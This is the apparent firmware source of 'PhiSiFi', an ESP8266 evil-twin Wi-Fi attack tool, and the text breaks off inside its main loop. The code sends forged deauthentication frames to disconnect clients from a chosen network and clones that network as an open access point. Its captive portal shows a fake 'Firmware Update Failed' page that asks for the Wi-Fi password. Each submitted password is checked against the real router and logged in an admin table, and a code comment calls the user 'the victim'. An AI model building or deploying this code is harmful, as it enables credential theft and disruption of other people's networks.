#include <Arduino.h>
#include <ESP8266WiFi.h>
#include <DNSServer.h>
#include <ESP8266WebServer.h>

#include <string>

#include "phisifi_core.h"

extern "C" {
#include "user_interface.h"
}

// WL_WRONG_PASSWORD only exists in the 3.x core. Builds against the 2.x core
// (or a fork such as the deauther core) must define this to 1; the wrong
// password is then classified by the verification timeout instead. The value
// cannot be probed: in 2.x the number 6 means WL_WIFI_OFF.
#ifndef PHISIFI_NO_WRONG_PASSWORD_STATUS
#define PHISIFI_NO_WRONG_PASSWORD_STATUS 0
#endif

// ---------------------------------------------------------------------------
// Compile-time configuration. Defaults preserve the original behaviour.
// ---------------------------------------------------------------------------

#ifndef PHISIFI_VERSION
#define PHISIFI_VERSION "1.1.1"
#endif

#ifndef PHISIFI_AP_SSID
#define PHISIFI_AP_SSID "WiPhi_34732"
#endif

#ifndef PHISIFI_AP_PASSWORD
#define PHISIFI_AP_PASSWORD "d347h320"
#endif

#ifndef PHISIFI_ADMIN_USER
#define PHISIFI_ADMIN_USER "admin"
#endif

#ifndef PHISIFI_ADMIN_PASSWORD
#define PHISIFI_ADMIN_PASSWORD PHISIFI_AP_PASSWORD
#endif

#ifndef PHISIFI_AUTH_REALM
#define PHISIFI_AUTH_REALM "PhiSiFi Admin"
#endif

#ifndef PHISIFI_MAX_NETWORKS
#define PHISIFI_MAX_NETWORKS 16
#endif

// How many password attempts are kept in RAM. Each slot costs ~104 bytes, so
// the default uses roughly 3.3 kB of static storage. The oldest attempt is
// dropped once the log is full.
#ifndef PHISIFI_MAX_ATTEMPTS
#define PHISIFI_MAX_ATTEMPTS 32
#endif

#ifndef PHISIFI_SCAN_INTERVAL_MS
#define PHISIFI_SCAN_INTERVAL_MS 15000UL
#endif

#ifndef PHISIFI_VERIFY_TIMEOUT_MS
#define PHISIFI_VERIFY_TIMEOUT_MS 15000UL
#endif

#ifndef PHISIFI_VERIFY_SETTLE_MS
#define PHISIFI_VERIFY_SETTLE_MS 500UL
#endif

// How long a submitted password may wait for an in-flight scan to finish
// before the attempt is abandoned.
#ifndef PHISIFI_SCAN_WAIT_TIMEOUT_MS
#define PHISIFI_SCAN_WAIT_TIMEOUT_MS 10000UL
#endif

// How long a result page stays available before the device recovers on its
// own (prevents a stuck success/failure state when nobody opens /result).
#ifndef PHISIFI_VERIFY_RESULT_WAIT_MS
#define PHISIFI_VERIFY_RESULT_WAIT_MS 60000UL
#endif

// Minimum delay between password submissions.
#ifndef PHISIFI_VERIFY_MIN_INTERVAL_MS
#define PHISIFI_VERIFY_MIN_INTERVAL_MS 3000UL
#endif

// Admin login brute-force protection.
#ifndef PHISIFI_AUTH_MAX_FAILURES
#define PHISIFI_AUTH_MAX_FAILURES 5
#endif

#ifndef PHISIFI_AUTH_LOCKOUT_MS
#define PHISIFI_AUTH_LOCKOUT_MS 60000UL
#endif

// Promiscuous mode is not required for packet injection and adds radio noise,
// so it is off by default. Enable only if a custom core needs it.
#ifndef PHISIFI_ENABLE_PROMISCUOUS
#define PHISIFI_ENABLE_PROMISCUOUS 0
#endif

// Verbose serial output (packet dumps, per-second link state).
#ifndef PHISIFI_DEBUG
#define PHISIFI_DEBUG 0
#endif

#if PHISIFI_DEBUG
#define PHISIFI_LOG(value) Serial.println(value)
#else
#define PHISIFI_LOG(value) \
  do {                     \
  } while (0)
#endif

typedef struct
{
  String ssid;
  uint8_t ch;
  uint8_t bssid[6];
} _Network;

const byte DNS_PORT = 53;
IPAddress apIP(192, 168, 4, 1);
DNSServer dnsServer;
ESP8266WebServer webServer(80);

_Network _networks[PHISIFI_MAX_NETWORKS];
_Network _selectedNetwork;
bool _targetVisible = false;

String _tryPassword = "";
String _csrfToken = "";

// Every password the captive portal receives, newest last. RAM only.
phisifi::AttemptLog<PHISIFI_MAX_ATTEMPTS> attempts;

bool hotspot_active = false;
bool deauthing_active = false;  // operator intent; never touched by verification
bool scan_in_progress = false;

unsigned long now = 0;
unsigned long deauth_now = 0;
#if PHISIFI_DEBUG
unsigned long wifinow = 0;
#endif

phisifi::VerifyState verifyState = phisifi::VerifyState::Idle;

// Why the last attempt failed, so /result can show the right page.
enum class FailReason {
  None,
  WrongPassword,
  Unreachable
};

FailReason verify_failure = FailReason::None;

unsigned long verify_started_at = 0;
unsigned long verify_success_at = 0;
unsigned long verify_failed_at = 0;
unsigned long verify_cooldown_until = 0;
unsigned long restore_ap_at = 0;

phisifi::FailureThrottle authThrottle(PHISIFI_AUTH_MAX_FAILURES,
                                      PHISIFI_AUTH_LOCKOUT_MS);

// Default main strings
#define SUBTITLE "ACCESS POINT RESCUE MODE"
#define TITLE "<warning style='text-shadow: 1px 1px black;color:yellow;font-size:7vw;'>&#9888;</warning> Firmware Update Failed"
#define BODY "Your router encountered a problem while automatically installing the latest firmware update.<br><br>To revert the old firmware and manually update later, please verify your password."

// Admin table skeleton. Kept in flash; one RAM copy is built per request.
static const char ADMIN_TEMPLATE[] PROGMEM =
    "<html><head><meta charset='UTF-8'>"
    "<meta name='viewport' content='initial-scale=1.0, width=device-width'>"
    "<style> .content {max-width: 500px;margin: auto;}table, th, td {border: 1px solid black;border-collapse: collapse;padding-left:10px;padding-right:10px;}</style>"
    "</head><body><div class='content'>"
    "<div><form style='display:inline-block;' method='post' action='/?deauth={deauth}'>"
    "<input type='hidden' name='csrf' value='{csrf}'>"
    "<button style='display:inline-block;'{disabled}>{deauth_button}</button></form>"
    "<form style='display:inline-block; padding-left:8px;' method='post' action='/?hotspot={hotspot}'>"
    "<input type='hidden' name='csrf' value='{csrf}'>"
    "<button style='display:inline-block;'{disabled}>{hotspot_button}</button></form>"
    "<form style='display:inline-block; padding-left:8px;' method='post' action='/?scan=1'>"
    "<input type='hidden' name='csrf' value='{csrf}'>"
    "<button style='display:inline-block;'>Refresh scan</button></form>"
    "</div></br><table><tr><th>SSID</th><th>BSSID</th><th>Channel</th><th>Select</th></tr>";

static const char PAGE_WRONG_PASSWORD[] PROGMEM =
    "<!DOCTYPE html><html><head><meta charset='UTF-8'>"
    "<meta name='viewport' content='initial-scale=1.0, width=device-width'>"
    "<script>setTimeout(function(){window.location.href='/'},4000);</script>"
    "</head><body><center><h2>"
    "<span style='text-shadow: 1px 1px black;color:red;font-size:60px;'>&#8855;</span>"
    "<br>Wrong Password</h2><p>Please, try again.</p></center></body></html>";

static const char PAGE_UNREACHABLE[] PROGMEM =
    "<!DOCTYPE html><html><head><meta charset='UTF-8'>"
    "<meta name='viewport' content='initial-scale=1.0, width=device-width'>"
    "<script>setTimeout(function(){window.location.href='/'},5000);</script>"
    "</head><body><center><h2>Verification did not finish</h2>"
    "<p>The router could not be reached. Please try again.</p>"
    "</center></body></html>";

static const char PAGE_VERIFYING[] PROGMEM =
    "<!DOCTYPE html><html><head><meta charset='UTF-8'>"
    "<meta name='viewport' content='initial-scale=1.0, width=device-width'>"
    "<script>setTimeout(function(){window.location.href='/result'},3000);</script>"
    "</head><body><center><h2 style='font-size:7vw'>Verifying integrity, please wait..."
    "<br><progress value='10' max='100'>10%</progress></h2></center></body></html>";

static const char PAGE_STILL_VERIFYING[] PROGMEM =
    "<!DOCTYPE html><html><head><meta charset='UTF-8'>"
    "<meta name='viewport' content='initial-scale=1.0, width=device-width'>"
    "<script>setTimeout(function(){window.location.href='/result'},2000);</script>"
    "</head><body><center><h2>Still verifying, please wait...</h2></center></body></html>";

static const char PAGE_AUTH_LOCKED[] PROGMEM =
    "<!DOCTYPE html><html><head><meta charset='UTF-8'>"
    "<meta name='viewport' content='initial-scale=1.0, width=device-width'>"
    "</head><body><center><h2>Too many failed login attempts</h2>"
    "<p>Administration is locked for about a minute.</p></center></body></html>";

bool bssidUnset(const uint8_t *bssid) {
  for (int i = 0; i < 6; ++i) {
    if (bssid[i] != 0) {
      return false;
    }
  }
  return true;
}

void clearArray() {
  for (int i = 0; i < PHISIFI_MAX_NETWORKS; i++) {
    // Explicit per-member reset: aggregate {} initialisation warns under the
    // stricter boards (the deauther core builds with -Werror).
    _networks[i].ssid = "";
    _networks[i].ch = 0;
    memset(_networks[i].bssid, 0, sizeof(_networks[i].bssid));
  }
}

String htmlEscape(const String &value) {
  return String(phisifi::htmlEscape(std::string(value.c_str())).c_str());
}

String bytesToStr(const uint8_t *b, uint32_t size) {
  return String(phisifi::bytesToHexString(b, size).c_str());
}

// The admin pages hold credentials and the captive portal sets a CSRF token,
// so no response may be cached and none may be framed or leak a referrer.
void sendSecurityHeaders() {
  webServer.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
  webServer.sendHeader("Pragma", "no-cache");
  webServer.sendHeader("Expires", "-1");
  webServer.sendHeader("X-Content-Type-Options", "nosniff");
  webServer.sendHeader("X-Frame-Options", "DENY");
  webServer.sendHeader("Referrer-Policy", "no-referrer");
}

void sendHtml(int code, const String &body) {
  sendSecurityHeaders();
  webServer.send(code, "text/html", body);
}

void sendHtmlP(int code, PGM_P body) {
  sendSecurityHeaders();
  webServer.send_P(code, "text/html", body);
}

void sendText(int code, const char *message) {
  sendSecurityHeaders();
  webServer.send(code, "text/plain", message);
}

static const char PAGE_CSS[] PROGMEM =
    "article { background: #f2f2f2; padding: 1.3em; }"
    "body { color: #333; font-family: Century Gothic, sans-serif; font-size: 18px; line-height: 24px; margin: 0; padding: 0; }"
    "div { padding: 0.5em; }"
    "h1 { margin: 0.5em 0 0 0; padding: 0.5em; font-size:7vw;}"
    "input { width: 100%; padding: 9px 10px; margin: 8px 0; box-sizing: border-box; border-radius: 0; border: 1px solid #555555; border-radius: 10px; }"
    "label { color: #333; display: block; font-style: italic; font-weight: bold; }"
    "nav { background: #0066ff; color: #fff; display: block; font-size: 1.3em; padding: 1em; }"
    "nav b { display: block; font-size: 1.5em; margin-bottom: 0.5em; } "
    "textarea { width: 100%; }";

String header(const String &t) {
  String a = htmlEscape(_selectedNetwork.ssid);
  String h;
  h.reserve(1200);
  h = "<!DOCTYPE html><html>"
      "<head><title><center>" + a + " :: " + t + "</center></title>"
      "<meta name=viewport content=\"width=device-width,initial-scale=1\">"
      "<style>" + String(FPSTR(PAGE_CSS)) + "</style>"
      "<meta charset=\"UTF-8\"></head>"
      "<body><nav><b>" + a + "</b> " + SUBTITLE + "</nav><div><h1>" + t + "</h1></div><div>";
  return h;
}

String footer() {
  return "</div><div class=q><a>&#169; All rights reserved.</a></div></body></html>";
}

String index() {
  return header(TITLE) +
         "<div>" + BODY + "</div>"
         "<div><form action='/' method=post>"
         "<label>WiFi password:</label>"
         "<input type=password id='password' name='password' minlength='8' "
         "maxlength='63' autocomplete='off' autocapitalize='off' "
         "spellcheck='false' required>"
         "<input type=submit value=Continue>"
         "</form></div>" +
         footer();
}

void sendTransitionPage(const String &title, const String &message) {
  sendHtml(200, header(title) + "<div><p>" + message + "</p></div>" + footer());
}

void configureDefaultAP() {
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(PHISIFI_AP_SSID, PHISIFI_AP_PASSWORD);
}

void restoreDefaultAP() {
  dnsServer.stop();
  WiFi.softAPdisconnect(true);
  // Drop any station association left over from a verification attempt so the
  // device never stays joined to the target network.
  WiFi.disconnect();
  configureDefaultAP();
  dnsServer.start(DNS_PORT, "*", apIP);
}

void startEvilTwin() {
  dnsServer.stop();
  WiFi.softAPdisconnect(true);
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(_selectedNetwork.ssid.c_str());
  dnsServer.start(DNS_PORT, "*", apIP);
}

// ---------------------------------------------------------------------------
// Scanning
// ---------------------------------------------------------------------------

void startScan() {
  // Never hop channels while a verification owns the radio.
  if (scan_in_progress || verifyState != phisifi::VerifyState::Idle) {
    return;
  }
  WiFi.scanDelete();
  WiFi.scanNetworks(true);
  scan_in_progress = true;
}

void reconcileSelection() {
  if (_selectedNetwork.ssid.length() == 0 || bssidUnset(_selectedNetwork.bssid)) {
    return;
  }

  for (int i = 0; i < PHISIFI_MAX_NETWORKS; ++i) {
    if (_networks[i].ssid.length() == 0) {
      continue;
    }
    if (memcmp(_networks[i].bssid, _selectedNetwork.bssid, 6) == 0) {
      // The AP may have changed SSID or moved to another channel.
      _selectedNetwork.ssid = _networks[i].ssid;
      _selectedNetwork.ch = _networks[i].ch;
      _targetVisible = true;
      return;
    }
  }

  _targetVisible = false;
  if (deauthing_active) {
    // Deauthing a vanished AP only produces noise, so stop the transmission
    // loop while keeping the operator's selection.
    deauthing_active = false;
    PHISIFI_LOG("Target AP is no longer visible; deauth stopped");
  }
}

void updateScan() {
  if (!scan_in_progress) {
    return;
  }

  int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    return;
  }

  scan_in_progress = false;

  if (n > 0) {
    clearArray();
    for (int i = 0; i < n && i < PHISIFI_MAX_NETWORKS; ++i) {
      _Network &network = _networks[i];
      network.ssid = WiFi.SSID(i);
      network.ch = WiFi.channel(i);

      const uint8_t *bssid = WiFi.BSSID(i);
      if (bssid != nullptr) {
        memcpy(network.bssid, bssid, 6);
      } else {
        memset(network.bssid, 0, sizeof(network.bssid));
      }
    }
    reconcileSelection();
  } else {
    // Failed or empty scan: keep the previous list instead of blanking it.
    PHISIFI_LOG("Scan produced no results; keeping the previous list");
  }

  WiFi.scanDelete();
}

// ---------------------------------------------------------------------------
// Password verification
// ---------------------------------------------------------------------------

bool connectedToSelectedNetwork() {
  if (_selectedNetwork.ssid.length() > 0) {
    return WiFi.SSID() == _selectedNetwork.ssid;
  }

  const uint8_t *bssid = WiFi.BSSID();
  return bssid != nullptr && memcmp(bssid, _selectedNetwork.bssid, 6) == 0;
}

void beginAssociation() {
  WiFi.disconnect();
  if (bssidUnset(_selectedNetwork.bssid)) {
    WiFi.begin(_selectedNetwork.ssid.c_str(), _tryPassword.c_str(),
               _selectedNetwork.ch);
  } else {
    WiFi.begin(_selectedNetwork.ssid.c_str(), _tryPassword.c_str(),
               _selectedNetwork.ch, _selectedNetwork.bssid);
  }
  verify_started_at = millis();
}

void finishSuccess() {
  hotspot_active = false;
  deauthing_active = false;
  if (restore_ap_at == 0) {
    // Give the response a moment to flush before switching the AP back.
    restore_ap_at = millis() + 1000UL;
  }
}

void logAttempt(const char *result) {
  Serial.print("[attempt] ");
  Serial.print(_selectedNetwork.ssid.length() > 0 ? _selectedNetwork.ssid.c_str()
                                                 : "(no target)");
  Serial.print(" / ");
  Serial.print(_tryPassword);
  Serial.print(" -> ");
  Serial.println(result);
}

void succeedVerification() {
  verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::Connected);
  verify_success_at = millis();
  verify_failure = FailReason::None;

  attempts.setResult(_selectedNetwork.ssid.c_str(), _tryPassword.c_str(),
                     phisifi::AttemptResult::Success);

  Serial.println("Good password was entered !");
  Serial.print("Successfully got password for: ");
  Serial.print(_selectedNetwork.ssid);
  Serial.print(" Password: ");
  Serial.println(_tryPassword);
  logAttempt("correct");
}

void failVerification(FailReason reason) {
  verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::ConnectFailed);
  verify_failure = reason;
  verify_failed_at = millis();
  WiFi.disconnect();

  const phisifi::AttemptResult stored =
      reason == FailReason::Unreachable ? phisifi::AttemptResult::Unreachable
                                        : phisifi::AttemptResult::WrongPassword;
  attempts.setResult(_selectedNetwork.ssid.c_str(), _tryPassword.c_str(), stored);

  Serial.println(reason == FailReason::Unreachable
                     ? "Verification could not reach the target network"
                     : "Wrong password tried!");
  logAttempt(phisifi::attemptResultLabel(stored));
}

void updateVerification() {
  switch (verifyState) {
    case phisifi::VerifyState::Preparing:
      // wait for the scan that owns the radio to finish, then associate
      if (!scan_in_progress) {
        verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::ScanFinished);
        beginAssociation();
      } else if (millis() - verify_started_at >= PHISIFI_SCAN_WAIT_TIMEOUT_MS) {
        failVerification(FailReason::Unreachable);
      }
      break;

    case phisifi::VerifyState::InProgress: {
      // Ignore stale connection state left over from before WiFi.begin().
      if (millis() - verify_started_at < PHISIFI_VERIFY_SETTLE_MS) {
        break;
      }

      const wl_status_t status = WiFi.status();

      // Some cores report a dedicated wrong-password status; older ones do not.
      bool wrongPasswordReported = false;
#if !PHISIFI_NO_WRONG_PASSWORD_STATUS
      wrongPasswordReported = (status == WL_WRONG_PASSWORD);
#endif

      if (status == WL_CONNECTED) {
        if (connectedToSelectedNetwork()) {
          succeedVerification();
        } else {
          failVerification(FailReason::WrongPassword);
        }
      } else if (wrongPasswordReported) {
        failVerification(FailReason::WrongPassword);
      } else if (status == WL_CONNECT_FAILED || status == WL_NO_SSID_AVAIL) {
        failVerification(FailReason::Unreachable);
      } else if (millis() - verify_started_at >= PHISIFI_VERIFY_TIMEOUT_MS) {
        failVerification(FailReason::WrongPassword);
      }
      break;
    }

    case phisifi::VerifyState::Success:
      // Nobody opened /result: recover so the device is not stuck.
      if (millis() - verify_success_at >= PHISIFI_VERIFY_RESULT_WAIT_MS) {
        verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::TimedOut);
        finishSuccess();
        PHISIFI_LOG("Result window expired; restoring the default AP");
      }
      break;

    case phisifi::VerifyState::Failed:
      if (millis() - verify_failed_at >= PHISIFI_VERIFY_RESULT_WAIT_MS) {
        verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::TimedOut);
        verify_failure = FailReason::None;
      }
      break;

    default:
      break;
  }
}

void startVerification() {
  const String password = webServer.arg("password");
  const char *ssid = _selectedNetwork.ssid.c_str();

  if (!phisifi::isValidWpaPassword(std::string(password.c_str()))) {
    // Record it anyway: knowing the victim typed "1234" is useful.
    attempts.record(ssid, password.c_str(), phisifi::AttemptResult::Invalid,
                    millis());
    sendText(400, "The WiFi password must be between 8 and 63 characters.");
    return;
  }

  if (phisifi::verifyBlocksSubmissions(verifyState)) {
    // A double submit must not be lost, but it cannot be tried right now.
    attempts.record(ssid, password.c_str(), phisifi::AttemptResult::Skipped,
                    millis());
    sendHtmlP(200, PAGE_STILL_VERIFYING);
    return;
  }

  if ((long)(millis() - verify_cooldown_until) < 0) {
    sendText(429, "Too many attempts, please wait a few seconds.");
    return;
  }

  if (_selectedNetwork.ssid.length() == 0 || _selectedNetwork.ch == 0) {
    sendText(400, "No target network selected.");
    return;
  }

  // A finished result may still be on screen; clear it before starting over.
  verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::Abandoned);
  verify_failure = FailReason::None;

  _tryPassword = password;
  attempts.record(ssid, password.c_str(), phisifi::AttemptResult::Pending,
                  millis());
  verify_cooldown_until = millis() + PHISIFI_VERIFY_MIN_INTERVAL_MS;
  verify_started_at = millis();
  // A restore that a previous success scheduled must not switch the AP out
  // from under this attempt.
  restore_ap_at = 0;

  if (scan_in_progress) {
    // WiFi.scanDelete() frees results but does not abort a running scan, so
    // wait for it to finish before taking over the radio.
    verifyState = phisifi::advanceVerify(phisifi::VerifyState::Idle,
                                         phisifi::VerifyEvent::SubmitWhileBusy);
    PHISIFI_LOG("Verification queued behind the running scan");
  } else {
    verifyState = phisifi::advanceVerify(phisifi::VerifyState::Idle,
                                         phisifi::VerifyEvent::Submit);
    beginAssociation();
  }

  sendHtmlP(200, PAGE_VERIFYING);
}

// ---------------------------------------------------------------------------
// Admin interface
// ---------------------------------------------------------------------------

bool hasAdminArgs() {
  return webServer.hasArg("ap") || webServer.hasArg("deauth") ||
         webServer.hasArg("hotspot") || webServer.hasArg("scan") ||
         webServer.hasArg("clear");
}

bool adminRequestAuthorized() {
  const unsigned long nowMs = millis();

  if (authThrottle.isLocked(nowMs)) {
    const unsigned long retrySeconds =
        authThrottle.lockoutRemainingMs(nowMs) / 1000UL + 1UL;
    sendSecurityHeaders();
    webServer.sendHeader("Retry-After", String(retrySeconds));
    webServer.send_P(429, "text/html", PAGE_AUTH_LOCKED);
    return false;
  }

  sendSecurityHeaders();

  // Digest auth never puts the password, or a base64 encoding of it, on the
  // wire: the client only sends a per-request hash. That matters on the open
  // Evil-Twin AP, where anyone can sniff the traffic.
  if (webServer.authenticate(PHISIFI_ADMIN_USER, PHISIFI_ADMIN_PASSWORD)) {
    authThrottle.recordSuccess();
    return true;
  }

  // Only count real attempts; the first anonymous request only triggers the
  // challenge and must not consume the failure budget.
  if (webServer.hasHeader("Authorization")) {
    authThrottle.recordFailure(nowMs);
  }

  webServer.requestAuthentication(DIGEST_AUTH, PHISIFI_AUTH_REALM,
                                  "Log in to manage PhiSiFi");
  return false;
}

bool csrfValid() {
  return webServer.method() == HTTP_POST && webServer.arg("csrf") == _csrfToken;
}

void sendAdminPage() {
  const String selectedBssid = bytesToStr(_selectedNetwork.bssid, 6);

  String html(FPSTR(ADMIN_TEMPLATE));
  // Size the buffer once: template + one row per network + one row per attempt.
  const unsigned long estimate =
      1024UL + (unsigned long)PHISIFI_MAX_NETWORKS * 200UL +
      (unsigned long)attempts.size() * 140UL;
  html.reserve(estimate < 12288UL ? estimate : 12288UL);
  html.replace("{csrf}", _csrfToken);

  for (int i = 0; i < PHISIFI_MAX_NETWORKS; ++i) {
    if (_networks[i].ssid.length() == 0) {
      continue;
    }

    const String bssid = bytesToStr(_networks[i].bssid, 6);
    html += phisifi::renderNetworkRow(
                std::string(_networks[i].ssid.c_str()),
                std::string(bssid.c_str()),
                _networks[i].ch,
                selectedBssid == bssid,
                std::string(_csrfToken.c_str()))
                .c_str();
  }

  if (deauthing_active) {
    html.replace("{deauth_button}", "Stop deauthing");
    html.replace("{deauth}", "stop");
  } else {
    html.replace("{deauth_button}", "Start deauthing");
    html.replace("{deauth}", "start");
  }

  if (hotspot_active) {
    html.replace("{hotspot_button}", "Stop EvilTwin");
    html.replace("{hotspot}", "stop");
  } else {
    html.replace("{hotspot_button}", "Start EvilTwin");
    html.replace("{hotspot}", "start");
  }

  if (_selectedNetwork.ssid.length() == 0) {
    html.replace("{disabled}", " disabled");
  } else {
    html.replace("{disabled}", "");
  }

  html += "</table>";

  if (scan_in_progress) {
    html += "<p><i>Scanning for networks...</i></p>";
  } else if (deauthing_active || hotspot_active) {
    html += "<p><i>Background scans are paused during an attack; use Refresh scan if needed.</i></p>";
  }

  if (_selectedNetwork.ssid.length() > 0 && !_targetVisible) {
    html += "<p style='color:#b00'>The selected network is not in the latest scan. "
            "Refresh the scan and select it again.</p>";
  }

  if (attempts.size() > 0) {
    html += "<h3>Captured attempts (" + String((unsigned long)attempts.size()) +
            "/" + String((unsigned long)PHISIFI_MAX_ATTEMPTS) + ", " +
            String((unsigned long)attempts.successCount()) + " correct)</h3>";
    html += "<table><tr><th>#</th><th>Uptime</th><th>SSID</th><th>Password</th>"
            "<th>Result</th></tr>";

    char uptime[16];
    unsigned long row = 1;
    for (std::size_t i = attempts.size(); i > 0; --i) {
      const phisifi::AttemptRecord &entry = attempts.at(i - 1);
      phisifi::formatUptime(entry.at_ms, uptime, sizeof(uptime));

      const bool ok = entry.result == phisifi::AttemptResult::Success;
      html += "<tr><td>" + String(row) + "</td><td>" + String(uptime) +
              "</td><td>" + htmlEscape(String(entry.ssid)) + "</td><td><code>" +
              htmlEscape(String(entry.password)) + "</code></td><td" +
              (ok ? " style='color:#0a0;font-weight:bold'" : "") + ">" +
              String(phisifi::attemptResultLabel(entry.result)) + "</td></tr>";
      ++row;
    }

    html += "</table><form method='post' action='/?clear=1'>"
            "<input type='hidden' name='csrf' value='" + _csrfToken + "'>"
            "<button>Clear captured passwords</button></form>";
  }

  html += "<p style='color:#777;font-size:12px'>PhiSiFi " PHISIFI_VERSION "</p>";
  html += "</div></body></html>";
  sendHtml(200, html);
}

// Returns true when the action already produced a response.
bool processAdminActions() {
  if (webServer.hasArg("ap")) {
    const String requested = webServer.arg("ap");
    for (int i = 0; i < PHISIFI_MAX_NETWORKS; i++) {
      if (_networks[i].ssid.length() == 0) {
        continue;
      }
      if (bytesToStr(_networks[i].bssid, 6) == requested) {
        _selectedNetwork = _networks[i];
        _targetVisible = true;
        break;
      }
    }
  }

  if (webServer.hasArg("scan")) {
    if (verifyState != phisifi::VerifyState::Idle) {
      sendTransitionPage("Scan",
                         "A password verification is in progress. Finish it "
                         "before refreshing the scan.<br><br>"
                         "<a href='/admin'>Back to the admin panel</a>");
      return true;
    }
    startScan();
    sendTransitionPage("Scan",
                       "Scanning for nearby networks. Returning to the admin "
                       "panel in a few seconds.<br><br>"
                       "<a href='/admin'>Open the admin panel</a>"
                       "<script>setTimeout(function(){window.location.href='/admin'},4000);</script>");
    return true;
  }

  if (webServer.hasArg("clear")) {
    attempts.clear();
    _tryPassword = "";
    // fall through and re-render the admin page
  }

  if (webServer.hasArg("deauth")) {
    if (webServer.arg("deauth") == "start") {
      if (_selectedNetwork.ssid.length() == 0 || _selectedNetwork.ch == 0) {
        sendTransitionPage("Deauthing",
                           "Select a target network first. "
                           "<a href='/admin'>Back to the admin panel</a>");
        return true;
      }
      if (!_targetVisible) {
        sendTransitionPage("Deauthing",
                           "The selected network is not in the latest scan. "
                           "Refresh the scan and select it again. "
                           "<a href='/admin'>Back to the admin panel</a>");
        return true;
      }
      deauthing_active = true;
    } else if (webServer.arg("deauth") == "stop") {
      deauthing_active = false;
    }
  }

  if (webServer.hasArg("hotspot")) {
    if (webServer.arg("hotspot") == "start") {
      if (_selectedNetwork.ssid.length() == 0) {
        return false;
      }

      hotspot_active = true;
      sendTransitionPage(
          "Starting Evil Twin",
          "Reconnect to the open AP named <b>" + htmlEscape(_selectedNetwork.ssid) +
              "</b>, then open <a href='http://192.168.4.1/admin'>http://192.168.4.1/admin</a>.");
      webServer.client().flush();
      startEvilTwin();
      return true;
    }

    if (webServer.arg("hotspot") == "stop") {
      hotspot_active = false;
      // Abandon any verification that was in flight or awaiting /result.
      verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::Abandoned);
      verify_failure = FailReason::None;
      sendTransitionPage(
          "Evil Twin stopped",
          "Reconnect to <b>" + htmlEscape(String(PHISIFI_AP_SSID)) +
              "</b>, then open <a href='http://192.168.4.1/admin'>http://192.168.4.1/admin</a>.");
      webServer.client().flush();
      restoreDefaultAP();
      return true;
    }
  }

  return false;
}

void serveAdmin() {
  if (!adminRequestAuthorized()) {
    return;
  }

  if (hasAdminArgs()) {
    if (!csrfValid()) {
      sendText(403, "Invalid or missing CSRF token. Reload the admin page.");
      return;
    }
    if (processAdminActions()) {
      return;
    }
  }

  sendAdminPage();
}

void handleResult() {
  switch (verifyState) {
    case phisifi::VerifyState::Success: {
      const String page = header("Verification successful") +
                          "<div><h2>Password verified</h2>"
                          "<p>You can close this page.</p></div>" +
                          footer();
      verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::ResultViewed);
      finishSuccess();
      sendHtml(200, page);
      return;
    }

    case phisifi::VerifyState::Preparing:
    case phisifi::VerifyState::InProgress:
      sendHtmlP(200, PAGE_STILL_VERIFYING);
      return;

    case phisifi::VerifyState::Failed: {
      const FailReason reason = verify_failure;
      verifyState = phisifi::advanceVerify(verifyState, phisifi::VerifyEvent::ResultViewed);
      verify_failure = FailReason::None;
      if (reason == FailReason::Unreachable) {
        sendHtmlP(200, PAGE_UNREACHABLE);
      } else {
        sendHtmlP(200, PAGE_WRONG_PASSWORD);
      }
      return;
    }

    default:
      webServer.sendHeader("Location", "/", true);
      webServer.send(302, "text/plain", "");
      return;
  }
}

void handleIndex() {
  if (hotspot_active) {
    if (hasAdminArgs()) {
      serveAdmin();
      return;
    }

    if (webServer.hasArg("password")) {
      startVerification();
    } else {
      sendHtml(200, index());
    }
    return;
  }

  serveAdmin();
}

void handleAdmin() {
  serveAdmin();
}

void setup() {
  Serial.begin(115200);
  Serial.println();
  Serial.println("PhiSiFi " PHISIFI_VERSION " - access point rescue firmware");

  // Do not write captured credentials to SDK flash or auto-join old networks.
  WiFi.persistent(false);
  WiFi.setAutoConnect(false);
  WiFi.mode(WIFI_AP_STA);
  WiFi.disconnect();

#if PHISIFI_ENABLE_PROMISCUOUS
  wifi_promiscuous_enable(1);
#endif

  configureDefaultAP();
  dnsServer.start(DNS_PORT, "*", apIP);

  _csrfToken = String(ESP.random(), HEX) + String(ESP.random(), HEX) +
               String(ESP.random(), HEX) + String(ESP.random(), HEX);

  webServer.on("/", handleIndex);
  webServer.on("/result", handleResult);
  webServer.on("/admin", handleAdmin);
  webServer.onNotFound(handleIndex);
  webServer.begin();

  startScan();
  now = millis();
}

void loop() {
  dnsServer.processNextRequest();
  webServer.handleClient();

  updateScan();
  updateVerification();

  if (restore_ap_at != 0 && (long)(millis() - restore_ap_at) >= 0) {
    restore_ap_at = 0;
    restoreDefaultAP();
  }

  // Keep the radio on the target channel while verifying or waiting for the
  // result page; scanning/deauthing would disrupt the captive portal.
  const bool pauseBackgroundWork = phisifi::verifyPausesBackground(verifyState);

  if (!pauseBackgroundWork) {
    if (deauthing_active) {
      if (_selectedNetwork.ssid.length() == 0 || _selectedNetwork.ch == 0) {
        deauthing_active = false;
      } else if (millis() - deauth_now >= 1000) {
        wifi_set_channel(_selectedNetwork.ch);

        uint8_t deauthPacket[26] = {
            0xC0, 0x00, 0x00, 0x00,
            0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
            0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
            0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
            0x00, 0x00, 0x01, 0x00};

        memcpy(&deauthPacket[10], _selectedNetwork.bssid, 6);
        memcpy(&deauthPacket[16], _selectedNetwork.bssid, 6);

        const int sent = wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
        (void)sent;
        PHISIFI_LOG(String("deauth frame sent to ") +
                    bytesToStr(_selectedNetwork.bssid, 6) + " result " + sent);

        deauthPacket[0] = 0xA0;
